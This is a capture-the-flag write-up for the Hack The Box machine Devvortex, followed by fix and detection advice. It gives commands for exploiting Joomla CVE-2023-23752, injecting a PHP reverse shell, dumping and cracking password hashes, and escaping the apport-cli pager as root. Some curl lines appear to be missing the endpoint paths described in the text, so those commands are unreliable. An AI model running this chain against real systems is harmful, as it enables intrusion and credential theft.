# Devvortex — Hack The Box

* **Difficulty:** Easy
* **OS:** Linux (Ubuntu / Joomla CMS)
* **Focus Areas:** Virtual Host Enumeration | Joomla Unauthenticated Information Disclosure (`CVE-2023-23752`) | PHP Template RCE | Apport-CLI Privilege Escalation (`CVE-2023-1326`)
* **Date Completed:** 2026-12-12

---

## 1. Executive Summary
**Devvortex** highlights the risk of exposing unpatched development subdomains and unhardened administrative utilities. Initial reconnaissance uncovered a virtual host (`dev.devvortex.htb`) running an outdated **Joomla CMS** instance vulnerable to **CVE-2023-23752**, allowing unauthenticated API access to cleartext database credentials. Authenticating to the Joomla administrator panel enabled remote code execution via a modified PHP template, yielding an initial shell as `www-data`. Enumerating the underlying MySQL database exposed cracked credentials for system user `logan`. Finally, abusing passwordless `sudo` permissions on `/usr/bin/apport-cli` (**CVE-2023-1326**) allowed breaking out of the `less` pager to escalate to `root`.

---

## 2. Reconnaissance & Enumeration

### Port Scan (`nmap`)
```bash
nmap -sC -sV -p- -T4 <TARGET_IP> -oN nmap_devvortex.txt
```
* **Port 22 (SSH):** OpenSSH
* **Port 80 (HTTP):** Nginx reverse proxy hosting `devvortex.htb`.

### Virtual Host Enumeration (`ffuf`)
```bash
ffuf -u http://devvortex.htb -H "Host: FUZZ.devvortex.htb" -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs <DEFAULT_SIZE>
```
* **Finding:** Discovered `dev.devvortex.htb` (`200 OK`) hosting a Joomla instance (`Joomla! 4.2.6`).

---

## 3. Initial Foothold (Joomla CVE-2023-23752 → PHP Template RCE)

### Step 1: Unauthenticated API Information Disclosure (`CVE-2023-23752`)
* **Vulnerability:** Improper access checks on Joomla's REST API endpoint (`/api/index.php/v1/config/application?public=true`) exposed sensitive configuration values without authentication.
* **Exploitation:**
```bash
curl -s "http://devvortex.htb" | jq .
```
* **Result:** Recovered database credentials (`lewis` / `[REDACTED_PASSWORD]`) for the `joomla` database.

### Step 2: Admin Panel Access & PHP Reverse Shell
* **Exploitation:** Logged into `http://devvortex.htb` using the recovered credentials. Navigated to **System → Site Templates → Cassiopeia Details and Files**, injected a PHP reverse shell into `error.php`, and triggered it:
```bash
# Start netcat listener
nc -lvnp 4444

# Trigger injected template file
curl http://devvortex.htb
```
* **Result:** Obtained an interactive shell as `www-data`.

---

## 4. Lateral Movement (MySQL Hash Dumping & Cracking)
* **Database Enumeration:** Connected to the local MySQL instance using the recovered `lewis` credentials and dumped the `sd4fg_users` table:
```bash
mysql -u lewis -p'[REDACTED_PASSWORD]' -D joomla -e "SELECT username, password FROM sd4fg_users;"
```
* **Hash Cracking (`hashcat` / `john`):**
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt logan_hash.txt
```
* **Lateral Movement:** Cracked the bcrypt hash for user `logan` (`[REDACTED_PASSWORD]`) and authenticated via SSH:
```bash
ssh logan@devvortex.htb
```
* **Result:** Logged in as `logan` and retrieved `user.txt`.

---

## 5. Privilege Escalation (`apport-cli` CVE-2023-1326)
* **Enumeration (`sudo -l`):**
```bash
sudo -l
# Output: (ALL : ALL) NOPASSWD: /usr/bin/apport-cli
```
* **Vulnerability Analysis (`CVE-2023-1326`):** `apport-cli` (< 2.26.1) invokes `less` as `root` when viewing crash reports, allowing arbitrary command execution via `!bash`.
* **Exploitation Steps:**
```bash
# Trigger apport-cli on an existing crash report (or generate one via sleep/SIGSEGV)
sudo /usr/bin/apport-cli -c /var/crash/<CRASH_FILE>.crash

# Select option 'V' (View report) to open the pager as root, then spawn a shell:
!/bin/bash
```
* **Result:** Escalated to `root` (`euid=0`) and retrieved `root.txt`.

---

## 6. Defensive Remediation & Detection (Cloud / AI Security Lens)

### How to Fix
1. **Patch Public-Facing CMS & APIs:** Upgrade Joomla beyond `4.2.8` to remediate `CVE-2023-23752`, and restrict access to staging/development subdomains (`dev.*`) behind a VPN, Zero-Trust proxy, or IP allow-list.
2. **Disable In-Browser Code/Template Editing:** Disable file editing inside CMS admin panels (`DISALLOW_FILE_EDIT`) so compromised admin accounts cannot write executable PHP/Python files to disk.
3. **Eliminate Credential Reuse & Patch OS Utilities:** Enforce unique credentials between database users and web admin accounts, upgrade `apport` to remediate `CVE-2023-1326`, and set `NOEXEC` in `/etc/sudoers` for binaries that invoke pagers.

### How to Detect
* **Web / API Logs:** Alert on unauthenticated HTTP `GET` requests targeting `/api/index.php/v1/config/application` with `public=true`.
* **Host Monitoring (`auditd` / Falco):** Monitor for unexpected shell processes (`sh` / `bash`) spawned as child processes of `www-data` or `apport-cli`.

### AI & Cloud Infrastructure Takeaway
* Development and staging subdomains (`dev.*`, `staging.*`) frequently expose unauthenticated API endpoints, debug dashboards, or default credentials. In AI/ML environments, leaving an unpatched staging endpoint (such as an internal Jupyter, MLflow, or model API portal) exposed to the internet creates a direct entry point to database secrets and cloud credentials.
